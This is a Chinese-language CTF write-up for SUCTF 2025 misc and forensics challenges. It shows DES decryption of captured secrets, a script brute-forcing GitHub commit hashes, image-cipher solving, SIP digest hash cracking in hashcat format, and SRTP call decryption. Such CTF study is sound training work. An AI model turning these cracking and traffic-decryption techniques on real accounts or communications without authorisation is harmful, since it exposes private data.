<!-- 来源：https://z3n1th1.com/2025/01/suctf2025-writeup/ ｜ 抓取：2026-10-13 17:49 ｜ 发布：2025-01-15 -->
# SUCTF2025 WriteUp

> 赛事：2025SUCTF ｜ 方向：collections ｜ 原文：https://z3n1th1.com/2025/01/suctf2025-writeup/
> 发布日期：2025-01-15 ｜ 抓取日期：2026-10-13
> 用途：本机离线查阅（`kb search --kind ctfwp`）。**版权归原作者**，不外发、不再分发。

# SUCTF2025 WriteUp

看本文前希望提醒自己

在使用 wireshark 的解密功能对某些协议解密之后请仔细观察因为可能它已经解密了是你没看到

在使用 wireshark 的解密功能对某些协议解密之后请仔细观察因为可能它已经解密了是你没看到

在使用 wireshark 的解密功能对某些协议解密之后请仔细观察因为可能它已经解密了是你没看到

这次比赛在 0xFFF 被大爹们带飞了,有点感慨的写了一些题,哎我要是会写 Java 和 dotnet 就好了,下面的 wp 有的也是复现的,先贴个官方 wp (如果后续还有一些题目复现出来的也会继续更新在此文章)

| 1 2 3 |

```
1

2

3
```

| https://github.com/team-su/SUCTF-2025 ez_solon wp：https://www.yuque.com/yulate/sd2qe4/lck4awbn2y0gslbr ez-micronaut wp：https://www.yuque.com/yulate/sd2qe4/af7s0tsqlccm5ipe |

```
https://github.com/team-su/SUCTF-2025

ez_solon wp：https://www.yuque.com/yulate/sd2qe4/lck4awbn2y0gslbr

ez-micronaut wp：https://www.yuque.com/yulate/sd2qe4/af7s0tsqlccm5ipe
```

## MISC

### SU_RealCheckin

直接看文件给的表情符号的英文单词首个字母就是
suctf{welcome_to_suctf_you_can_really_dance}

### SU_checkin 🩸

可以在 wireshark 里面直接字符串搜索 flag ，可以跟踪到下面这个

很明显的密码，但是这里因为是cmdline会保护命令行的密码不显示完全,而且看得到是 sepasswordlen23SUCT ,那很明显是SUCTF然后差三位（我是直接猜的666没爆破）所以密码就是 sepasswordlen23SUCTF666 网上找了个解密的脚本

| 1 2 3 4 5 6 7 8 9 10 11 12 13 14 15 16 17 18 19 20 21 22 23 24 25 26 27 28 29 30 31 32 33 34 35 36 37 |

```
1

 2

 3

 4

 5

 6

 7

 8

 9

10

11

12

13

14

15

16

17

18

19

20

21

22

23

24

25

26

27

28

29

30

31

32

33

34

35

36

37
```

| import base64 import hashlib import re import os from Crypto.Cipher import DES def get_derived_key ( password , salt , count ): key = password + salt for i in range ( count ): m = hashlib . md5 ( key ) key = m . digest () return ( key [: 8 ], key [ 8 :]) def decrypt ( msg , password ): msg_bytes = base64 . b64decode ( msg ) # 先解码 Base64 salt = msg_bytes [: 8 ] # 获取盐值 enc_text = msg_bytes [ 8 :] # 获取加密文本 ( dk , iv ) = get_derived_key ( password , salt , 1000 ) # 获取密钥和初始化向量 crypter = DES . new ( dk , DES . MODE_CBC , iv ) # 创建 DES 解密器 text = crypter . decrypt ( enc_text ) # 解密数据 # 去除填充字节 return re . sub ( r '[\x01-\x08]' , '' , text . decode ( "utf-8" )) def main (): # 已经加密的密文 (Base64 编码的) msg = b "ElV+bGCnJYHVR8m23GLhprTGY0gHi/tNXBkGBtQusB/zs0uIHHoXMJoYd6oSOoKuFWmAHYrxkbg=" passwd = b "SePassWordLen23SUCTF666" # 解密所需的密码 # 调用解密函数 decrypted_msg = decrypt ( msg , passwd ) print ( f "Decrypted msg: { decrypted_msg } " ) if __name__ == "__main__" : main () Decrypted msg : SUCTF { 338 dbe11 - e9f6 - 4e46 - b1e5 - eca84fb6af3f } |

```
import
 
base64

import
 
hashlib

import
 
re

import
 
os

from
 
Crypto.Cipher
 
import
 
DES

def
 
get_derived_key
(
password
,
 
salt
,
 
count
):

 
key
 
=
 
password
 
+
 
salt

 
for
 
i
 
in
 
range
(
count
):

 
m
 
=
 
hashlib
.
md5
(
key
)

 
key
 
=
 
m
.
digest
()

 
return
 
(
key
[:
8
],
 
key
[
8
:])

def
 
decrypt
(
msg
,
 
password
):

 
msg_bytes
 
=
 
base64
.
b64decode
(
msg
)
 
# 先解码 Base64

 
salt
 
=
 
msg_bytes
[:
8
]
 
# 获取盐值

 
enc_text
 
=
 
msg_bytes
[
8
:]
 
# 获取加密文本

 
(
dk
,
 
iv
)
 
=
 
get_derived_key
(
password
,
 
salt
,
 
1000
)
 
# 获取密钥和初始化向量

 
crypter
 
=
 
DES
.
new
(
dk
,
 
DES
.
MODE_CBC
,
 
iv
)
 
# 创建 DES 解密器

 
text
 
=
 
crypter
.
decrypt
(
enc_text
)
 
# 解密数据

 
# 去除填充字节

 
return
 
re
.
sub
(
r
'[\x01-\x08]'
,
 
''
,
 
text
.
decode
(
"utf-8"
))

def
 
main
():

 
# 已经加密的密文 (Base64 编码的)

 
msg
 
=
 
b
"ElV+bGCnJYHVR8m23GLhprTGY0gHi/tNXBkGBtQusB/zs0uIHHoXMJoYd6oSOoKuFWmAHYrxkbg="

 
passwd
 
=
 
b
"SePassWordLen23SUCTF666"
 
# 解密所需的密码

 

 
# 调用解密函数

 
decrypted_msg
 
=
 
decrypt
(
msg
,
 
passwd
)

 
print
(
f
"Decrypted msg: 
{
decrypted_msg
}
"
)

if
 
__name__
 
==
 
"__main__"
:

 
main
()

Decrypted
 
msg
:
 
SUCTF
{
338
dbe11
-
e9f6
-
4e46
-
b1e5
-
eca84fb6af3f
}
```

### SU_forensics 🩸🩸

看着题目的提示说运行了某些命令之后用" sudo reboot “重启了主机，接着他按照网上清除入侵记录的方法先” rm -rf .bash_history “然后” history -c “删除了所有的命令记录,直接用strings开搜 sudo reboot ,最后在第二个vmdk文件搜到了

| 1 2 3 |

```
1

2

3
```

| 1650679-echo "My secret has disappeared from this space and time, and you will never be able to find it." 1650680-curl -s -o /dev/null https://www.cnblogs.com/cuisha12138/p/18631364 1650681:sudo reboot |

```
1650679-echo 
"My secret has disappeared from this space and time, and you will never be able to find it."

1650680-curl -s -o /dev/null https://www.cnblogs.com/cuisha12138/p/18631364

1650681:sudo reboot
```

直接打开发现被删除了看不到但是有 Wayback Machine

https://github.com/testtttsu/homework

看得到是恢复删除的 commit 记录，也留了三位 a4b ,可以写个脚本爆破

| 1 2 3 4 5 6 7 8 9 10 11 12 13 14 15 16 17 18 19 20 21 22 23 24 25 26 27 28 29 30 31 32 33 34 35 36 37 38 39 40 41 42 43 44 45 46 47 48 49 50 51 52 53 54 55 56 57 58 59 60 61 62 63 64 65 66 67 68 69 70 |

```
1

 2

 3

 4

 5

 6

 7

 8

 9

10

11

12

13

14

15

16

17

18

19

20

21

22

23

24

25

26

27

28

29

30

31

32

33

34

35

36

37

38

39

40

41

42

43

44

45

46

47

48

49

50

51

52

53

54

55

56

57

58

59

60

61

62

63

64

65

66

67

68

69

70
```

| import requests import time import random import string from requests.adapters import HTTPAdapter from urllib3.util.retry import Retry class GitCommitChecker : def __init__ ( self , base_url , retries = 5 , timeout = 10 ): self . base_url = base_url self . session = self . create_session ( retries ) self . timeout = timeout def create_session ( self , retries ): """Create and configure the requests session.""" session = requests . Session () retry_strategy = Retry ( total = retries , backoff_factor = 0.5 , status_forcelist = [ 429 , 500 , 502 , 503 , 504 ], ) session . mount ( 'http://' , HTTPAdapter ( max_retries = retry_strategy )) session . mount ( 'https://' , HTTPAdapter ( max_retries = retry_strategy )) return session def check_commit ( self , commit_hash ): """Check if the commit exists by sending a HEAD request.""" url = f " { self . base_url } /commit/ { commit_hash } " try : response = self . session . head ( url , timeout = self . timeout ) if response . status_code == 200 : print ( f "Valid commit found: { url } " ) return True except requests . exceptions . RequestException as e : print ( f "Error with commit { commit_hash } : { e } " ) return False def generate_hashes ( self ): """Generate hash combinations to be tested.""" hex_chars = string . hexdigits . lower () for part1 in hex_chars : for part2 in hex_chars : for part3 in hex_chars : for part4 in hex_chars : yield f " { part1 }{ part2 }{ part3 }{ part4 } " def find_commit ( self , skip_hash = "6129" ): """Try to find the valid commit hash.""" for commit_hash in self . generate_hashes (): if commit_hash == skip_hash : continue print ( f "Trying hash: { commit_hash } " ) if self . check_commit ( commit_hash ): return commit_hash time . sleep ( 0.2 ) # Avoid hitting the server too quickly return None def main (): base_url = "https://github.com/testtttsu/homework" checker = GitCommitChecker ( base_url ) found_commit = checker . find_commit () if found_commit : print ( f "Suspicious commit found: { found_commit } " ) else : print ( "No suspicious commit found." ) if __name__ == "__main__" : main () |

```
import
 
requests

import
 
time

import
 
random

import
 
string

from
 
requests.adapters
 
import
 
HTTPAdapter

from
 
urllib3.util.retry
 
import
 
Retry

class
 
GitCommitChecker
:

 
def
 
__init__
(
self
,
 
base_url
,
 
retries
=
5
,
 
timeout
=
10
):

 
self
.
base_url
 
=
 
base_url

 
self
.
session
 
=
 
self
.
create_session
(
retries
)

 
self
.
timeout
 
=
 
timeout

 

 
def
 
create_session
(
self
,
 
retries
):

 
"""Create and configure the requests session."""

 
session
 
=
 
requests
.
Session
()

 
retry_strategy
 
=
 
Retry
(

 
total
=
retries
,
 

 
backoff_factor
=
0.5
,

 
status_forcelist
=
[
429
,
 
500
,
 
502
,
 
503
,
 
504
],

 
)

 
session
.
mount
(
'http://'
,
 
HTTPAdapter
(
max_retries
=
retry_strategy
))

 
session
.
mount
(
'https://'
,
 
HTTPAdapter
(
max_retries
=
retry_strategy
))

 
return
 
session

 
def
 
check_commit
(
self
,
 
commit_hash
):

 
"""Check if the commit exists by sending a HEAD request."""

 
url
 
=
 
f
"
{
self
.
base_url
}
/commit/
{
commit_hash
}
"

 
try
:

 
response
 
=
 
self
.
session
.
head
(
url
,
 
timeout
=
self
.
timeout
)

 
if
 
response
.
status_code
 
==
 
200
:

 
print
(
f
"Valid commit found: 
{
url
}
"
)

 
return
 
True

 
except
 
requests
.
exceptions
.
RequestException
 
as
 
e
:

 
print
(
f
"Error with commit 
{
commit_hash
}
: 
{
e
}
"
)

 
return
 
False

 
def
 
generate_hashes
(
self
):

 
"""Generate hash combinations to be tested."""

 
hex_chars
 
=
 
string
.
hexdigits
.
lower
()

 
for
 
part1
 
in
 
hex_chars
:

 
for
 
part2
 
in
 
hex_chars
:

 
for
 
part3
 
in
 
hex_chars
:

 
for
 
part4
 
in
 
hex_chars
:

 
yield
 
f
"
{
part1
}{
part2
}{
part3
}{
part4
}
"

 
def
 
find_commit
(
self
,
 
skip_hash
=
"6129"
):

 
"""Try to find the valid commit hash."""

 
for
 
commit_hash
 
in
 
self
.
generate_hashes
():

 
if
 
commit_hash
 
==
 
skip_hash
:

 
continue

 
print
(
f
"Trying hash: 
{
commit_hash
}
"
)

 
if
 
self
.
check_commit
(
commit_hash
):

 
return
 
commit_hash

 
time
.
sleep
(
0.2
)
 
# Avoid hitting the server too quickly

 
return
 
None

def
 
main
():

 
base_url
 
=
 
"https://github.com/testtttsu/homework"

 
checker
 
=
 
GitCommitChecker
(
base_url
)

 

 
found_commit
 
=
 
checker
.
find_commit
()

 

 
if
 
found_commit
:

 
print
(
f
"Suspicious commit found: 
{
found_commit
}
"
)

 
else
:

 
print
(
"No suspicious commit found."
)

if
 
__name__
 
==
 
"__main__"
:

 
main
()
```

https://github.com/testtttsu/homework/commit/1227#diff-353f7b5da4feff34508ce73fb5c080cb3c78b45cbe96bdfa3572c4cabe46a4da

拿下来运行脚本执行后得到一个zip，密码其实没有遮挡完全就是 2phxMo8iUE2bAVvdsBwZ 得到的图片其实细看能发现有 27 种符号,那就当成 26 个字母加空格,数量最多的为空格,然后可以计算每个图像小块的平均 RGB 值(用 imagehash 和 opencv 也可以)然后可以按次序对应一个字母,结果丢 quipqiup 做字典攻击,然后得到的大抵是这样,然后可以发现其实后面的是 Pangram ,缺少的就是最后的 flag 为 SUCTF{HAVEFUN}

| 1 2 3 4 5 6 7 8 9 10 11 12 |

```
1

 2

 3

 4

 5

 6

 7

 8

 9

10

11

12
```

| A QUICK ZEPHYR BLOW VEXING DAFT JIM FRED SPECIALIZED IN THE JOB OF MAKING VERY QABALISTIC WAX TOYS SIX FRENZIED KINGS VOWED TO ABOLISH MY QUITE PITIFUL JOUSTS MAY JO EQUAL MY FOOLISH RECORD BY SOLVING SIX PUZZLES A WEEK HARRY IS JOGGING QUICKLY WHICH AXED ZEN MONKS WITH ABUNDANT VAPOR DUMPY KIBITZER JINGLES AS QUIXOTIC OVERFLOWS NYMPH SING FOR QUICK JIGS VEX BUD IN ZESTFUL TWILIGHT SIMPLE FOX HELD QUARTZ DUCK JUST BY WING STRONG BRICK QUIZ WHANGS JUMPY FOX VIVIDLY GHOSTS IN MEMORY PICKS UP QUARTZ AND VALUABLE ONYX JEWELS PENSIVE WIZARDS MAKE TOXIC BREW FOR THE EVIL QATARI KING AND WRY JACK ALL OUTDATED QUERY ASKED BY FIVE WATCH EXPERTS AMAZED THE JUDGE |

```
A QUICK ZEPHYR BLOW VEXING DAFT JIM

FRED SPECIALIZED IN THE JOB OF MAKING VERY QABALISTIC WAX TOYS

SIX FRENZIED KINGS VOWED TO ABOLISH MY QUITE PITIFUL JOUSTS

MAY JO EQUAL MY FOOLISH RECORD BY SOLVING SIX PUZZLES A WEEK

HARRY IS JOGGING QUICKLY WHICH AXED ZEN MONKS WITH ABUNDANT VAPOR

DUMPY KIBITZER JINGLES AS QUIXOTIC OVERFLOWS

NYMPH SING FOR QUICK JIGS VEX BUD IN ZESTFUL TWILIGHT

SIMPLE FOX HELD QUARTZ DUCK JUST BY WING

STRONG BRICK QUIZ WHANGS JUMPY FOX VIVIDLY

GHOSTS IN MEMORY PICKS UP QUARTZ AND VALUABLE ONYX JEWELS

PENSIVE WIZARDS MAKE TOXIC BREW FOR THE EVIL QATARI KING AND WRY JACK

ALL OUTDATED QUERY ASKED BY FIVE WATCH EXPERTS AMAZED THE JUDGE
```

脚本如下

| 1 2 3 4 5 6 7 8 9 10 11 12 13 14 15 16 17 18 19 20 21 22 23 24 25 26 27 28 29 30 31 32 33 34 35 36 37 38 39 40 41 42 43 44 45 46 47 48 49 50 51 52 53 54 55 56 57 58 59 60 61 62 63 64 65 66 67 68 69 70 71 72 73 74 75 76 77 78 79 80 81 82 83 84 85 86 87 88 89 90 91 |

```
1

 2

 3

 4

 5

 6

 7

 8

 9

10

11

12

13

14

15

16

17

18

19

20

21

22

23

24

25

26

27

28

29

30

31

32

33

34

35

36

37

38

39

40

41

42

43

44

45

46

47

48

49

50

51

52

53

54

55

56

57

58

59

60

61

62

63

64

65

66

67

68

69

70

71

72

73

74

75

76

77

78

79

80

81

82

83

84

85

86

87

88

89

90

91
```

| from collections import Counter from string import ascii_uppercase from PIL import Image , ImageDraw , ImageFont import numpy as np import random import json ROW = 12 COL = 69 # [1] 读取图片并切块、提取特征向量 image = Image . open ( "E:\CTF\Competitions\XCTF\9th\SUCTF\SU_forensics\homework-main\secret\lost_flag.png" ) image = image . convert ( 'RGB' ) width , height = image . size grid_height = height // ROW grid_width = width // COL grids = [[ None for _ in range ( COL )] for _ in range ( ROW )] for i in range ( ROW ): for j in range ( COL ): left , top = j * grid_width , i * grid_height right , bottom = left + grid_width , top + grid_height grids [ i ][ j ] = image . crop (( left , top , right , bottom )) feature_vectors = [[ np . mean ( grids [ i ][ j ], axis = ( 0 , 1 )) for j in range ( COL )] for i in range ( ROW )] # [2] 利用特征向量对小块进行聚类 THRESHOLD = 0.1 # 相似度阈值 groups : list [ list [ tuple [ int , int ]]] = [] for i in range ( ROW ): for j in range ( COL ): current_feature = feature_vectors [ i ][ j ] if sum ( current_feature ) == 0 : continue found_group = False for group in groups : representative_feature = feature_vectors [ group [ 0 ][ 0 ]][ group [ 0 ][ 1 ]] if np . linalg . norm ( np . array ( current_feature ) - np . array ( representative_feature )) < THRESHOLD : group . append (( i , j )) found_group = True break if not found_group : groups . append ([( i , j )]) # [3] 用字母对小块进行标记 girds_mark = [[ 0 for _ in range ( COL )] for _ in range ( ROW )] for idx , group in enumerate ( groups ): for ( i , j ) in group : girds_mark [ i ][ j ] = idx + 1 # 出现次数最多的视为空格（事实也确实如此） counter = Counter ([ i for row in girds_mark for i in row if i != 0 ]) space = counter . most_common ( 1 )[ 0 ][ 0 ] table = { i : ascii_uppercase [ idx ] for idx , i in enumerate ( [ idx for idx in range ( 1 , len ( groups ) + 1 ) if idx != space ])} table [ space ] = ' ' table [ 0 ] = '' content = '' for i in range ( ROW ): for j in range ( COL ): content += table [ girds_mark [ i ][ j ]] content += ' \n ' print ( content ) # 将这一步的输出内容使用 quipqiup.com 解密，得到密码表 # [4] 根据密码表解密 trans_table = str . maketrans ( ascii_uppercase , 'AQUICKZEPHYRBLOWVXNGDFTJMS' ) plaintext = content . translate ( trans_table ) # [5] 寻找每行没有出现的字母，得到最终结果 for row in plaintext . split ( ' \n ' ): for ch in ascii_uppercase : if ch not in row : print ( ch , end = '' ) break else : print ( ' ' , end = '' ) print () |

```
from
 
collections
 
import
 
Counter

from
 
string
 
import
 
ascii_uppercase

from
 
PIL
 
import
 
Image
,
 
ImageDraw
,
 
ImageFont

import
 
numpy
 
as
 
np

import
 
random

import
 
json

ROW
 
=
 
12

COL
 
=
 
69

# [1] 读取图片并切块、提取特征向量

image
 
=
 
Image
.
open
(
"E:\CTF\Competitions\XCTF\9th\SUCTF\SU_forensics\homework-main\secret\lost_flag.png"
)

image
 
=
 
image
.
convert
(
'RGB'
)

width
,
 
height
 
=
 
image
.
size

grid_height
 
=
 
height
 
//
 
ROW

grid_width
 
=
 
width
 
//
 
COL

grids
 
=
 
[[
None
 
for
 
_
 
in
 
range
(
COL
)]
 
for
 
_
 
in
 
range
(
ROW
)]

for
 
i
 
in
 
range
(
ROW
):

 
for
 
j
 
in
 
range
(
COL
):

 
left
,
 
top
 
=
 
j
 
*
 
grid_width
,
 
i
 
*
 
grid_height

 
right
,
 
bottom
 
=
 
left
 
+
 
grid_width
,
 
top
 
+
 
grid_height

 
grids
[
i
][
j
]
 
=
 
image
.
crop
((
left
,
 
top
,
 
right
,
 
bottom
))

feature_vectors
 
=
 
[[
np
.
mean
(
grids
[
i
][
j
],
 
axis
=
(
0
,
 
1
))

 
for
 
j
 
in
 
range
(
COL
)]
 
for
 
i
 
in
 
range
(
ROW
)]

# [2] 利用特征向量对小块进行聚类

THRESHOLD
 
=
 
0.1
 
# 相似度阈值

groups
:
 
list
[
list
[
tuple
[
int
,
 
int
]]]
 
=
 
[]

for
 
i
 
in
 
range
(
ROW
):

 
for
 
j
 
in
 
range
(
COL
):

 
current_feature
 
=
 
feature_vectors
[
i
][
j
]

 
if
 
sum
(
current_feature
)
 
==
 
0
:

 
continue

 
found_group
 
=
 
False

 
for
 
group
 
in
 
groups
:

 
representative_feature
 
=
 
feature_vectors
[
group
[
0
][
0
]][
group
[
0
][
1
]]

 
if
 
np
.
linalg
.
norm
(
np
.
array
(
current_feature
)
 
-

 
np
.
array
(
representative_feature
))
 
<
 
THRESHOLD
:

 
group
.
append
((
i
,
 
j
))

 
found_group
 
=
 
True

 
break

 
if
 
not
 
found_group
:

 
groups
.
append
([(
i
,
 
j
)])

# [3] 用字母对小块进行标记

girds_mark
 
=
 
[[
0
 
for
 
_
 
in
 
range
(
COL
)]
 
for
 
_
 
in
 
range
(
ROW
)]

for
 
idx
,
 
group
 
in
 
enumerate
(
groups
):

 
for
 
(
i
,
 
j
)
 
in
 
group
:

 
girds_mark
[
i
][
j
]
 
=
 
idx
 
+
 
1

# 出现次数最多的视为空格（事实也确实如此）

counter
 
=
 
Counter
([
i
 
for
 
row
 
in
 
girds_mark
 
for
 
i
 
in
 
row
 
if
 
i
 
!=
 
0
])

space
 
=
 
counter
.
most_common
(
1
)[
0
][
0
]

table
 
=
 
{
i
:
 
ascii_uppercase
[
idx
]
 
for
 
idx
,
 
i
 
in
 
enumerate
(

 
[
idx
 
for
 
idx
 
in
 
range
(
1
,
 
len
(
groups
)
 
+
 
1
)
 
if
 
idx
 
!=
 
space
])}

table
[
space
]
 
=
 
' '

table
[
0
]
 
=
 
''

content
 
=
 
''

for
 
i
 
in
 
range
(
ROW
):

 
for
 
j
 
in
 
range
(
COL
):

 
content
 
+=
 
table
[
girds_mark
[
i
][
j
]]

 
content
 
+=
 
'
\n
'

print
(
content
)

# 将这一步的输出内容使用 quipqiup.com 解密，得到密码表

# [4] 根据密码表解密

trans_table
 
=
 
str
.
maketrans
(
ascii_uppercase
,
 
'AQUICKZEPHYRBLOWVXNGDFTJMS'
)

plaintext
 
=
 
content
.
translate
(
trans_table
)

# [5] 寻找每行没有出现的字母，得到最终结果

for
 
row
 
in
 
plaintext
.
split
(
'
\n
'
):

 
for
 
ch
 
in
 
ascii_uppercase
:

 
if
 
ch
 
not
 
in
 
row
:

 
print
(
ch
,
 
end
=
''
)

 
break

 
else
:

 
print
(
' '
,
 
end
=
''
)

print
()
```

### SU_VOIP

| 1 2 |

```
1

2
```

| 密码部分的 第一个压缩包的密码是：boss密码+字符 第二个压缩包密码是：hash(字符+boss密码) hint:1.ASR whisper 2. DTMF 3. echo 'xxxx' | sha256sum (kali) |

```
密码部分的 第一个压缩包的密码是：boss密码+字符 第二个压缩包密码是：hash(字符+boss密码)

hint:1.ASR whisper 2. DTMF 3. echo 'xxxx' | sha256sum (kali)
```

在 tcp.stream eq 7 有个通过 sip 的 message 请求传输 base64 编码的 7z 压缩包,然后 http 流中有一个加密的 flag.7z 流量中有 RTP 协议的数据,但是这里直接选择 wireshark 的电话选择 VOIP 然后用 RTP 播放器播放听到的只有铃声和一些噪声，于是查看了一下协议发现以 UDP 为主然后发现也有存在单向的 RTP 流和大量连续的 UDP 的包，于是这里在进行协议解析的时候同时把 RTP_UDP 勾选上重新解析一次

于是这样就可以重新解析之后再次查看 RTP 流就会发现很多条数据流，然后在第一条里面就有通话

然后分析一下听出重点的句子就是关于密码的部分(连读的 eight 8s 真有点神,哎还是我雅思听力只有 6 分导致的要是 8 分可能就不需要考虑这么久),可以跑 whisper 就听的清晰

| 1 2 3 4 5 6 7 8 9 10 11 12 13 14 15 16 17 18 19 20 21 22 23 24 25 26 27 28 |

```
1

 2

 3

 4

 5

 6

 7

 8

 9

10

11

12

13

14

15

16

17

18

19

20

21

22

23

24

25

26

27

28
```

| 员工A：嘿，小李，你最近有没有注意到公司的通话系统有些变化？ Employee A: Hey, Xiao Li, have you noticed any changes in the company's call system recently? 员工B：哦，是的，我听说过。好像是要进行安全升级。 Employee B: Oh, yes, I've heard about it. It seems like there's going to be a security upgrade. 员工A：没错，IT部门发了通知，说下周一开始会更新系统，可能会有短暂的中断。 Employee A: That's right, the IT department sent out a notice saying they will update the system starting next Monday, and there might be a brief interruption. 员工B：那我们得提醒大家提前做好准备，以免影响工作。 Employee B: Then we need to remind everyone to prepare in advance to avoid affecting work. 对话二： 员工A：小李，你知道老板的电脑密码吗？我需要访问一些重要文件。 Employee A: Xiao Li, do you know the boss's computer password? I need to access some important files. 员工B：哈哈，老板的密码总是很简单。他经常用同一个密码。 Employee B: Haha, the boss's password is always simple. He often uses the same one. 员工A：真的吗？那重要文件的密码呢？ Employee A: Really? What about the password for important files? 员工B：如果是重要文件，他通常会在后面加上8个8。别忘了，老板的工号是1003。 Employee B: If it's an important file, he usually adds eight 8s at the end. Don't forget, the boss's employee number is 1003. 员工A：明白了，这样就好办多了。 Employee A: Got it, that makes it much easier. |

```
员工A：嘿，小李，你最近有没有注意到公司的通话系统有些变化？

Employee A: Hey, Xiao Li, have you noticed any changes in the company's call system recently?

员工B：哦，是的，我听说过。好像是要进行安全升级。

Employee B: Oh, yes, I've heard about it. It seems like there's going to be a security upgrade.

员工A：没错，IT部门发了通知，说下周一开始会更新系统，可能会有短暂的中断。

Employee A: That's right, the IT department sent out a notice saying they will update the system starting next Monday, and there might be a brief interruption.

员工B：那我们得提醒大家提前做好准备，以免影响工作。

Employee B: Then we need to remind everyone to prepare in advance to avoid affecting work.

对话二：

员工A：小李，你知道老板的电脑密码吗？我需要访问一些重要文件。

Employee A: Xiao Li, do you know the boss's computer password? I need to access some important files.

员工B：哈哈，老板的密码总是很简单。他经常用同一个密码。

Employee B: Haha, the boss's password is always simple. He often uses the same one.

员工A：真的吗？那重要文件的密码呢？

Employee A: Really? What about the password for important files?

员工B：如果是重要文件，他通常会在后面加上8个8。别忘了，老板的工号是1003。

Employee B: If it's an important file, he usually adds eight 8s at the end. Don't forget, the boss's employee number is 1003.

员工A：明白了，这样就好办多了。

Employee A: Got it, that makes it much easier.
```

这里说到工号是 1003 那我们可以重点看 sip 协议的事件里面 id 为 1003 的事件,然后跟进一下数据

看着是考察 SIP digest authentication ,然后可以根据获取到的信息去写哈希，具体格式可以看下面的

https://hashcat.net/forum/thread-6571.html

| 1 |

```
1
```

| $sip$***[username]*[realm]*GET*[uri_protocol]*[uri_ip]*[uri_port]*[nonce]*[clientNonce]*[nonceCount]*[qop]*MD5*[response] |

```
$sip$***[username]*[realm]*GET*[uri_protocol]*[uri_ip]*[uri_port]*[nonce]*[clientNonce]*[nonceCount]*[qop]*MD5*[response]
```

| 1 2 |

```
1

2
```

| $sip$*192.168.223.154*192.168.223.131*1003*asterisk*REGISTER*sip*192.168.223.154*5060*1736015639/c5e07e8c27420ad301ce1c58122c4ad3*de945f5309484651b55f8c8ae2cdd69c*00000001*auth*MD5*5f449ec78c45bd3bf595d8e66a5d5cda verde351971 |

```
$sip$*192.168.223.154*192.168.223.131*1003*asterisk*REGISTER*sip*192.168.223.154*5060*1736015639/c5e07e8c27420ad301ce1c58122c4ad3*de945f5309484651b55f8c8ae2cdd69c*00000001*auth*MD5*5f449ec78c45bd3bf595d8e66a5d5cda

verde351971
```

于是到这里第一个压缩包的密码就知道了就是 verde35197188888888 ,解密后得到一个 decrypt.key 是一个 RSA 私钥文件,然后查看流量中还有 TLS 的流量然后端口为 5061 其实就是一个加密的 SIP 通话,于是在这里导入一下私钥

看解密后的流量还发现了 SRTP 协议然后搜到了类似的文章

https://atcomsystems.ca/2023/03/31/extreme-voip-troubleshooting-decrypt-tls-sip-and-srtp/

我们需要把 SRTP 的流量解密回 RTP 然后最后再得到音频再进行 DTMF 于是我们先去追踪 TLS 流解密后的 OK 的数据包的 SDP 中找到内联密钥来实现 srtp-decrypt

于是这里我们先都导出一下 SRTP 数据包然后用上面链接给的 项目 进行解密,这里根据 RTP 和 SRTP 的长度直接过滤出所有的数据包然后重新导出为新的 PCAP 文件,在这里有很多内联密钥,一个一个试直到密钥为 wjhGQIssJovzw2XVYYuF0Q6xcDOgXNiFMLIJE4m 的时候可以解密所有的对话

| 1 |

```
1
```

| ./srtp-decrypt -k wjhGQIssJovzw2XVYYulF0Q6xcDOgXNiFMLIJE4m < 111.pcap >output.txt |

```
./srtp-decrypt -k wjhGQIssJovzw2XVYYulF0Q6xcDOgXNiFMLIJE4m < 111.pcap >output.txt
```

frame 33555 dropped: decoding failed 'Permission denied' 如果出现类似的没关系看导出的文件是否有内容就可以，然后将 txt 文件使用 File>Import HEX Dump 将其导入 Wireshark (关于导入记得选择 UDP 作为协议并输入一些假端口号 )
然后得到以下对话

| 1 2 3 4 5 6 7 8 9 10 11 12 13 14 15 16 17 18 19 20 21 22 23 24 25 26 |

```
1

 2

 3

 4

 5

 6

 7

 8

 9

10

11

12

13

14

15

16

17

18

19

20

21

22

23

24

25

26
```

| 1老板：你好，王先生，感谢你今天能过来讨论我们的供货合同。 Boss: Hello, Mr. Wang, thank you for coming to discuss our supply contract today. 2供应商：您好，很高兴能再次合作。我们这次的报价和交货时间都做了一些调整，希望能更符合您的需求。 Supplier: Hello, it's a pleasure to work together again. We've made some adjustments to our pricing and delivery schedule this time, hoping to better meet your needs. 3老板：好的，我刚好在记录一些重要信息，请稍等……（开始在键盘上敲打） Boss: Okay, I'm just recording some important information, please hold on... 4供应商：当然，您请便。 Supplier: Of course, please go ahead. 5老板：（一边敲打键盘一边说）抱歉，我正在记录一组密码，您知道的，现在信息安全很重要。 Boss: (while typing) Sorry, I'm recording a password, you know, information security is very important nowadays. 6供应商：是的，安全问题不容忽视。 Supplier: Yes, security issues cannot be ignored. 7老板：我最近发现我原来的密码使用方法不太安全，现在我喜欢用记录的密码和常用密码组合起来，然后进行哈希运算作为我机密文件的密码，这样就更安全了。 Boss: I recently discovered that my original way of using passwords wasn't very secure. Now I like to combine recorded passwords with common ones and then hash them to use as passwords for my confidential files, making it more secure. 8供应商：这是个好主意，能有效提升安全性。 Supplier: That's a good idea, it can effectively enhance security. 9老板：没错，这样即使有人知道了其中一个密码，也无法轻易破解我的账户。 Boss: Exactly, this way, even if someone knows one of the passwords, they can't easily crack my account. |

```
1老板：你好，王先生，感谢你今天能过来讨论我们的供货合同。

Boss: Hello, Mr. Wang, thank you for coming to discuss our supply contract today.

2供应商：您好，很高兴能再次合作。我们这次的报价和交货时间都做了一些调整，希望能更符合您的需求。

Supplier: Hello, it's a pleasure to work together again. We've made some adjustments to our pricing and delivery schedule this time, hoping to better meet your needs.

3老板：好的，我刚好在记录一些重要信息，请稍等……（开始在键盘上敲打）

Boss: Okay, I'm just recording some important information, please hold on... 

4供应商：当然，您请便。

Supplier: Of course, please go ahead.

5老板：（一边敲打键盘一边说）抱歉，我正在记录一组密码，您知道的，现在信息安全很重要。

Boss: (while typing) Sorry, I'm recording a password, you know, information security is very important nowadays.

6供应商：是的，安全问题不容忽视。

Supplier: Yes, security issues cannot be ignored.

7老板：我最近发现我原来的密码使用方法不太安全，现在我喜欢用记录的密码和常用密码组合起来，然后进行哈希运算作为我机密文件的密码，这样就更安全了。

Boss: I recently discovered that my original way of using passwords wasn't very secure. Now I like to combine recorded passwords with common ones and then hash them to use as passwords for my confidential files, making it more secure.

8供应商：这是个好主意，能有效提升安全性。

Supplier: That's a good idea, it can effectively enhance security.

9老板：没错，这样即使有人知道了其中一个密码，也无法轻易破解我的账户。

Boss: Exactly, this way, even if someone knows one of the passwords, they can't easily crack my account.
```

